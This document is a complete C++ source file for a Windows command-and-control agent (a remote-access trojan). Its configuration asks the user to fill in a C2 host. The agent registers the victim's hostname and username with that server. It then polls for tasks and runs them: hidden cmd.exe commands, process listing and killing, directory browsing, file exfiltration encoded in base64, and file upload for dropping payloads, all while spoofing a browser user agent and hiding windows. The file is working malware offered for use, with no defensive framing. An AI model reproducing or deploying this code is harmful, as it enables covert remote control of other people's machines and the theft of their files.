# agent/main.cpp
# Build (MSVC): cl /std:c++17 /W4 /EHsc /DUNICODE /D_UNICODE agent\main.cpp winhttp.lib ws2_32.lib shell32.lib user32.lib advapi32.lib
# Build (CMake): see CMakeLists.txt
#include <windows.h>
#include <winhttp.h>
#include <tlhelp32.h>
#include <shlobj.h>
#include <Lmcons.h>

#include <algorithm>
#include <cstdint>
#include <cstdio>
#include <string>
#include <vector>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "advapi32.lib")

namespace cfg {
    // FILL: set to your C2 host (or pass host/port as CLI args: agent.exe your-host.onrender.com 443)
    constexpr wchar_t kDefaultHost[] = L"YOUR-APP.onrender.com";
    constexpr INTERNET_PORT kDefaultPort = 443;
    constexpr bool kUseTls = true; // Render/free hosts serve HTTPS
    constexpr DWORD kPollMs = 2000;
    constexpr DWORD kReconnectMinMs = 2000;
    constexpr DWORD kReconnectMaxMs = 30000;
}

struct HttpResponse {
    DWORD status = 0;
    std::string body;
    bool ok = false;
};

static std::string WideToUtf8(const std::wstring& w) {
    if (w.empty()) return {};
    int len = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    std::string out(len, '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), out.data(), len, nullptr, nullptr);
    return out;
}

static std::wstring Utf8ToWide(const std::string& s) {
    if (s.empty()) return {};
    int len = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), nullptr, 0);
    std::wstring out(len, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), out.data(), len);
    return out;
}

static std::string JsonEscape(const std::string& in) {
    std::string out;
    out.reserve(in.size() + 8);
    for (unsigned char c : in) {
        switch (c) {
            case '\\': out += "\\\\"; break;
            case '"':  out += "\\\""; break;
            case '\b': out += "\\b"; break;
            case '\f': out += "\\f"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (c < 0x20) { char buf[7]; std::snprintf(buf, sizeof(buf), "\\u%04x", c); out += buf; }
                else out += static_cast<char>(c);
        }
    }
    return out;
}

static std::string JsonUnescape(const std::string& in) {
    std::string out; out.reserve(in.size());
    for (size_t i = 0; i < in.size(); ++i) {
        if (in[i] != '\\' || i + 1 >= in.size()) { out += in[i]; continue; }
        char n = in[i + 1];
        if (n == '"' || n == '\\' || n == '/') { out += n; ++i; continue; }
        if (n == 'b') { out += '\b'; ++i; continue; }
        if (n == 'f') { out += '\f'; ++i; continue; }
        if (n == 'n') { out += '\n'; ++i; continue; }
        if (n == 'r') { out += '\r'; ++i; continue; }
        if (n == 't') { out += '\t'; ++i; continue; }
        if (n == 'u' && i + 5 < in.size()) {
            unsigned int code = 0;
            if (std::sscanf(in.c_str() + i + 2, "%4x", &code) == 1) {
                out += (code < 0x80) ? static_cast<char>(code) : '?';
                i += 5; continue;
            }
        }
        out += in[i];
    }
    return out;
}

static std::string ExtractJsonString(const std::string& json, const std::string& key) {
    const std::string needle = "\"" + key + "\"";
    size_t pos = json.find(needle); if (pos == std::string::npos) return {};
    pos = json.find(':', pos + needle.size()); if (pos == std::string::npos) return {};
    pos++; while (pos < json.size() && (json[pos] == ' ' || json[pos] == '\t' || json[pos] == '\r' || json[pos] == '\n')) pos++;
    if (pos >= json.size() || json[pos] != '"') return {};
    pos++; std::string raw; bool esc = false;
    for (; pos < json.size(); ++pos) {
        char c = json[pos];
        if (esc) { raw += '\\'; raw += c; esc = false; continue; }
        if (c == '\\') { esc = true; continue; }
        if (c == '"') break;
        raw += c;
    }
    return JsonUnescape(raw);
}

static std::vector<std::string> ExtractObjectsFromTasksArray(const std::string& json) {
    std::vector<std::string> out;
    size_t pos = json.find("\"tasks\""); if (pos == std::string::npos) return out;
    pos = json.find('[', pos); if (pos == std::string::npos) return out;
    int depth = 0; size_t start = std::string::npos;
    for (size_t i = pos; i < json.size(); ++i) {
        char c = json[i];
        if (c == '{') { if (depth == 0) start = i; depth++; }
        else if (c == '}') { depth--; if (depth == 0 && start != std::string::npos) { out.push_back(json.substr(start, i - start + 1)); start = std::string::npos; } }
        else if (c == ']' && depth == 0) break;
    }
    return out;
}

static const std::string kB64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
static std::string Base64Encode(const std::vector<uint8_t>& data) {
    std::string out; out.reserve(((data.size() + 2) / 3) * 4);
    size_t i = 0;
    while (i + 2 < data.size()) {
        uint32_t n = (uint32_t(data[i]) << 16) | (uint32_t(data[i + 1]) << 8) | uint32_t(data[i + 2]);
        out += kB64[(n >> 18) & 63]; out += kB64[(n >> 12) & 63]; out += kB64[(n >> 6) & 63]; out += kB64[n & 63];
        i += 3;
    }
    if (i + 1 == data.size()) { uint32_t n = uint32_t(data[i]) << 16; out += kB64[(n >> 18) & 63]; out += kB64[(n >> 12) & 63]; out += "=="; }
    else if (i + 2 == data.size()) { uint32_t n = (uint32_t(data[i]) << 16) | (uint32_t(data[i + 1]) << 8); out += kB64[(n >> 18) & 63]; out += kB64[(n >> 12) & 63]; out += kB64[(n >> 6) & 63]; out += '='; }
    return out;
}

static bool Base64Decode(const std::string& in, std::vector<uint8_t>& out) {
    std::vector<int> val(256, -1); for (int i = 0; i < 64; ++i) val[(unsigned char)kB64[i]] = i;
    out.clear(); int acc = 0, bits = 0;
    for (unsigned char c : in) {
        if (c == '=') break; if (c == ' ' || c == '\n' || c == '\r' || c == '\t') continue;
        int v = val[c]; if (v < 0) return false;
        acc = (acc << 6) | v; bits += 6;
        if (bits >= 8) { bits -= 8; out.push_back(static_cast<uint8_t>((acc >> bits) & 0xFF)); }
    }
    return true;
}

static HttpResponse HttpRequest(const std::wstring& host, INTERNET_PORT port, bool tls,
                                const std::wstring& method, const std::wstring& path,
                                const std::string& body, const std::wstring& extraHeaders = L"") {
    HttpResponse resp;
    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,
                                     WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return resp;
    DWORD timeout = 15000;
    WinHttpSetTimeouts(hSession, timeout, timeout, timeout, timeout);
    HINTERNET hConnect = WinHttpConnect(hSession, host.c_str(), port, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return resp; }
    DWORD flags = tls ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, method.c_str(), path.c_str(), nullptr,
                                            WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return resp; }
    std::wstring headers = L"Content-Type: application/json\r\n";
    if (!extraHeaders.empty()) headers += extraHeaders;
    BOOL sent = WinHttpSendRequest(hRequest, headers.c_str(), (DWORD)headers.size(),
                                   (LPVOID)body.data(), (DWORD)body.size(), (DWORD)body.size(), 0);
    if (sent && WinHttpReceiveResponse(hRequest, nullptr)) {
        DWORD status = 0; DWORD statusSize = sizeof(status);
        WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                            WINHTTP_HEADER_NAME_BY_INDEX, &status, &statusSize, WINHTTP_NO_HEADER_INDEX);
        resp.status = status;
        std::string out; DWORD avail = 0;
        do {
            avail = 0; if (!WinHttpQueryDataAvailable(hRequest, &avail) || avail == 0) break;
            size_t old = out.size(); out.resize(old + avail); DWORD read = 0;
            if (!WinHttpReadData(hRequest, out.data() + old, avail, &read)) { out.resize(old); break; }
            out.resize(old + read);
        } while (avail > 0);
        resp.body = out; resp.ok = (status >= 200 && status < 300);
    }
    WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
    return resp;
}

static std::string GetHostname() {
    wchar_t buf[MAX_COMPUTERNAME_LENGTH + 1] = {}; DWORD sz = MAX_COMPUTERNAME_LENGTH + 1;
    if (GetComputerNameW(buf, &sz)) return WideToUtf8(buf);
    return "unknown-host";
}
static std::string GetUsernameStr() {
    wchar_t buf[UNLEN + 1] = {}; DWORD sz = UNLEN + 1;
    if (GetUserNameW(buf, &sz)) return WideToUtf8(buf);
    return "unknown-user";
}
static std::string GetOsVersion() {
    SYSTEM_INFO si{}; GetNativeSystemInfo(&si);
    const char* arch = "x86";
    if (si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_AMD64) arch = "x64";
    else if (si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_ARM64) arch = "arm64";
    return std::string("Windows-") + arch;
}

static std::string RunCommandCapture(const std::string& cmd, DWORD timeoutMs) {
    SECURITY_ATTRIBUTES sa{}; sa.nLength = sizeof(sa); sa.bInheritHandle = TRUE;
    HANDLE readPipe = nullptr, writePipe = nullptr;
    if (!CreatePipe(&readPipe, &writePipe, &sa, 0)) return "error: CreatePipe failed";
    SetHandleInformation(readPipe, HANDLE_FLAG_INHERIT, 0);
    STARTUPINFOW si{}; si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    si.hStdOutput = writePipe; si.hStdError = writePipe; si.hStdInput = GetStdHandle(STD_INPUT_HANDLE);
    PROCESS_INFORMATION pi{};
    std::wstring cmdLine = L"cmd.exe /C " + Utf8ToWide(cmd);
    std::vector<wchar_t> mutableCmd(cmdLine.begin(), cmdLine.end()); mutableCmd.push_back(L'\0');
    BOOL ok = CreateProcessW(nullptr, mutableCmd.data(), nullptr, nullptr, TRUE,
                             CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    CloseHandle(writePipe);
    if (!ok) { CloseHandle(readPipe); return "error: CreateProcess failed"; }
    std::string output; DWORD start = GetTickCount();
    for (;;) {
        DWORD wait = WaitForSingleObject(pi.hProcess, 100);
        DWORD avail = 0;
        if (PeekNamedPipe(readPipe, nullptr, 0, nullptr, &avail, nullptr) && avail > 0) {
            char buf[4096]; DWORD read = 0; DWORD toRead = (avail < sizeof(buf)) ? avail : (DWORD)sizeof(buf);
            if (ReadFile(readPipe, buf, toRead, &read, nullptr) && read > 0) {
                output.append(buf, buf + read);
                if (output.size() > 1024 * 1024) { output += "\n[output truncated]"; TerminateProcess(pi.hProcess, 1); break; }
            }
        }
        if (wait == WAIT_OBJECT_0) {
            for (;;) { char tail[4096]; DWORD read = 0; if (!ReadFile(readPipe, tail, sizeof(tail), &read, nullptr) || read == 0) break; if (output.size() < 1024 * 1024) output.append(tail, tail + read); }
            break;
        }
        if (GetTickCount() - start > timeoutMs) { TerminateProcess(pi.hProcess, 1); output += "\n[timeout]"; break; }
    }
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(readPipe);
    if (output.empty()) output = "(no output)";
    return output;
}

static std::string HandleSysinfo() {
    std::string out;
    out += "hostname: " + GetHostname() + "\n";
    out += "user: " + GetUsernameStr() + "\n";
    out += "os: " + GetOsVersion() + "\n";
    out += "pid: " + std::to_string(GetCurrentProcessId()) + "\n";
    char path[MAX_PATH] = {}; DWORD n = GetModuleFileNameA(nullptr, path, MAX_PATH);
    out += "exe: " + std::string(path, path + n) + "\n";
    return out;
}
static std::string HandlePwd() {
    wchar_t buf[MAX_PATH] = {}; DWORD n = GetCurrentDirectoryW(MAX_PATH, buf);
    if (n == 0 || n >= MAX_PATH) return "error: GetCurrentDirectory failed";
    return WideToUtf8(std::wstring(buf, buf + n));
}
static std::string HandleCd(const std::string& args) {
    if (args.empty()) return "error: missing path";
    if (!SetCurrentDirectoryW(Utf8ToWide(args).c_str())) return "error: SetCurrentDirectory failed";
    return HandlePwd();
}
static std::string HandleLs(const std::string& args) {
    std::string dir = args.empty() ? "." : args;
    std::wstring pattern = Utf8ToWide(dir);
    if (!pattern.empty() && pattern.back() != L'\\' && pattern.back() != L'/') pattern += L"\\";
    pattern += L"*";
    WIN32_FIND_DATAW fd{}; HANDLE h = FindFirstFileW(pattern.c_str(), &fd);
    if (h == INVALID_HANDLE_VALUE) return "error: FindFirstFile failed";
    std::string out;
    do {
        std::wstring name = fd.cFileName; if (name == L"." || name == L"..") continue;
        bool isDir = (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0;
        ULARGE_INTEGER size{}; size.HighPart = fd.nFileSizeHigh; size.LowPart = fd.nFileSizeLow;
        out += isDir ? "[D] " : "[F] "; out += WideToUtf8(name);
        if (!isDir) out += " (" + std::to_string(size.QuadPart) + ")";
        out += "\n";
    } while (FindNextFileW(h, &fd));
    FindClose(h);
    return out.empty() ? "(empty)" : out;
}
static std::string HandlePs() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return "error: CreateToolhelp32Snapshot failed";
    PROCESSENTRY32W pe{}; pe.dwSize = sizeof(pe); std::string out;
    if (Process32FirstW(snap, &pe)) { do { out += std::to_string(pe.th32ProcessID) + "\t" + WideToUtf8(pe.szExeFile) + "\n"; } while (Process32NextW(snap, &pe)); }
    CloseHandle(snap);
    return out.empty() ? "(no processes)" : out;
}
static std::string HandleKill(const std::string& args) {
    if (args.empty()) return "error: missing pid";
    DWORD pid = 0; try { pid = static_cast<DWORD>(std::stoul(args)); } catch (...) { return "error: invalid pid"; }
    HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pid); if (!h) return "error: OpenProcess failed";
    BOOL ok = TerminateProcess(h, 1); CloseHandle(h);
    return ok ? "killed" : "error: TerminateProcess failed";
}
static std::string HandleDownload(const std::string& args) {
    if (args.empty()) return "error: missing path";
    HANDLE h = CreateFileW(Utf8ToWide(args).c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return "error: cannot open file";
    LARGE_INTEGER sz{}; if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0 || sz.QuadPart > 5 * 1024 * 1024) { CloseHandle(h); return "error: file too large (max 5MB) or size unreadable"; }
    std::vector<uint8_t> data((size_t)sz.QuadPart); DWORD read = 0;
    if (!ReadFile(h, data.data(), (DWORD)data.size(), &read, nullptr)) { CloseHandle(h); return "error: ReadFile failed"; }
    CloseHandle(h); data.resize(read);
    return "B64:" + Base64Encode(data);
}
static std::string HandleUpload(const std::string& args) {
    size_t sep = args.find('|'); if (sep == std::string::npos) return "error: expected <dest>|<base64>";
    std::string dest = args.substr(0, sep); std::string b64 = args.substr(sep + 1);
    if (dest.empty()) return "error: missing dest path";
    std::vector<uint8_t> data; if (!Base64Decode(b64, data)) return "error: invalid base64";
    HANDLE h = CreateFileW(Utf8ToWide(dest).c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return "error: cannot create file";
    DWORD written = 0; BOOL ok = WriteFile(h, data.data(), (DWORD)data.size(), &written, nullptr); CloseHandle(h);
    if (!ok || written != data.size()) return "error: WriteFile failed";
    return "uploaded " + std::to_string(written) + " bytes to " + dest;
}
static std::string HandleShell(const std::string& args) {
    if (args.empty()) return "error: missing command";
    return RunCommandCapture(args, 30000);
}

struct CommandResult { bool ok; std::string output; };
static CommandResult Dispatch(const std::string& cmd, const std::string& args, bool& shouldExit) {
    if (cmd == "ping")     return {true, "pong"};
    if (cmd == "sysinfo")  return {true, HandleSysinfo()};
    if (cmd == "pwd")      return {true, HandlePwd()};
    if (cmd == "cd")       return {true, HandleCd(args)};
    if (cmd == "ls")       return {true, HandleLs(args)};
    if (cmd == "shell")    { auto o = HandleShell(args); return {o.rfind("error:", 0) != 0, o}; }
    if (cmd == "ps")       return {true, HandlePs()};
    if (cmd == "kill")     { auto o = HandleKill(args); return {o.rfind("error:", 0) != 0, o}; }
    if (cmd == "download") { auto o = HandleDownload(args); return {o.rfind("error:", 0) != 0 && o.rfind("B64:", 0) == 0, o}; }
    if (cmd == "upload")   { auto o = HandleUpload(args); return {o.rfind("error:", 0) != 0, o}; }
    if (cmd == "exit")     { shouldExit = true; return {true, "agent exiting"}; }
    return {false, "error: unknown command: " + cmd};
}

static std::string MakeAgentId() { return GetHostname() + "-" + std::to_string(GetCurrentProcessId()); }

static bool RegisterAgent(const std::wstring& host, INTERNET_PORT port, bool tls, const std::string& agentId) {
    std::string body = std::string("{\"id\":\"") + JsonEscape(agentId) + "\",\"hostname\":\"" + JsonEscape(GetHostname()) +
                       "\",\"user\":\"" + JsonEscape(GetUsernameStr()) + "\",\"os\":\"" + JsonEscape(GetOsVersion()) + "\"}";
    HttpResponse r = HttpRequest(host, port, tls, L"POST", L"/api/agent/register", body);
    return r.ok;
}
static void SendResult(const std::wstring& host, INTERNET_PORT port, bool tls, const std::string& agentId,
                       const std::string& taskId, const std::string& cmd, bool ok, const std::string& output) {
    std::string body = std::string("{\"task_id\":\"") + JsonEscape(taskId) + "\",\"cmd\":\"" + JsonEscape(cmd) +
                       "\",\"ok\":" + (ok ? "true" : "false") + ",\"output\":\"" + JsonEscape(output) + "\"}";
    HttpRequest(host, port, tls, L"POST", L"/api/agent/" + Utf8ToWide(agentId) + L"/result", body);
}

int wmain(int argc, wchar_t** argv) {
    std::wstring host = cfg::kDefaultHost;
    INTERNET_PORT port = cfg::kDefaultPort;
    bool tls = cfg::kUseTls;
    if (argc >= 2) host = argv[1];
    if (argc >= 3) port = static_cast<INTERNET_PORT>(std::wcstoul(argv[2], nullptr, 10));

    const std::string agentId = MakeAgentId();
    DWORD backoff = cfg::kReconnectMinMs;

    for (;;) {
        if (!RegisterAgent(host, port, tls, agentId)) {
            Sleep(backoff);
            backoff = (std::min)(backoff * 2, cfg::kReconnectMaxMs);
            continue;
        }
        backoff = cfg::kReconnectMinMs;
        for (;;) {
            HttpResponse r = HttpRequest(host, port, tls, L"GET", L"/api/agent/" + Utf8ToWide(agentId) + L"/tasks", "");
            if (!r.ok) break; // reconnect
            auto objs = ExtractObjectsFromTasksArray(r.body);
            for (const auto& obj : objs) {
                std::string taskId = ExtractJsonString(obj, "task_id");
                std::string cmd = ExtractJsonString(obj, "cmd");
                std::string args = ExtractJsonString(obj, "args");
                bool shouldExit = false;
                CommandResult cr = Dispatch(cmd, args, shouldExit);
                SendResult(host, port, tls, agentId, taskId, cmd, cr.ok, cr.output);
                if (shouldExit) return 0;
            }
            Sleep(cfg::kPollMs);
        }
        Sleep(backoff);
        backoff = (std::min)(backoff * 2, cfg::kReconnectMaxMs);
    }
}
